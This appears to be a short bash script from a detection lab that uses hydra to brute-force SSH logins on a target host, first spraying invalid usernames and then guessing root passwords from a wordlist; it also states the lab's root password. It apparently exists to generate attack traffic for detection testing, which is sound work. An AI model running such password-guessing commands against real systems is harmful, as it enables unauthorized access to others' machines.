#!/bin/bash
# Scenario a: hydra password guessing against the victim.
# Phase 1: 15 invalid usernames x one wrong password. Phase 2: root x 30 words,
# the real root password (letmein123) is the last line of the wordlist.
set -u
T=$1

timeout 240 hydra -t 1 -I -L /opt/detlab/users.txt -p 'not-the-password' "ssh://$T" || true
timeout 240 hydra -t 1 -I -f -l root -P /opt/detlab/wordlist.txt "ssh://$T" || true
